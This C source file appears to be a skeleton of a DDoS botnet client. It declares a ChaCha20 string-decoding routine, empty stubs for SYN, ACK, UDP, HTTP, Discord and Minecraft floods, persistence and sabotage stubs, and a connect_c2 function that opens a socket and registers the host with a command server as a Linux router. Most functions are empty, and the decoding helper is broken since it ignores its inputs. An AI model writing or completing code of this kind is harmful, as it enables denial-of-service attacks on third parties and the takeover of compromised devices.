#include <stdint.h>
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/in.h>

void chacha20_xor(const uint8_t *key, uint32_t counter, const uint8_t *nonce, uint8_t *buf, uint32_t len);

void xor_add(int id, const uint8_t *enc, int len) {
    uint8_t buf[64];
    uint8_t k[32] = {0}, n[12] = {0};
    chacha20_xor(k, 1, n, buf, (uint32_t)len);
}

void flood_syn(void) {}
void flood_ack(void) {}
void flood_stomp(void) {}
void flood_udpraw(void) {}
void flood_http(void) {}
void flood_discord(void) {}
void flood_mccps(void) {}
void flood_mcping(void) {}
void flood_mcjoin(void) {}
void floods_init(void) {}
void killall_attacks(void) {}
void persistence_deploy(void) {}
void sabotage_deploy(void) {}

int connect_c2(void) {
    struct sockaddr_in srv = {0};
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    printf("connection_create: socket created, c2_fd = %d\n", fd);
    connect(fd, (struct sockaddr *)&srv, sizeof(srv));
    send(fd, "REGISTER linux router 1 16 8 v6\n", 32, 0);
    return fd;
}
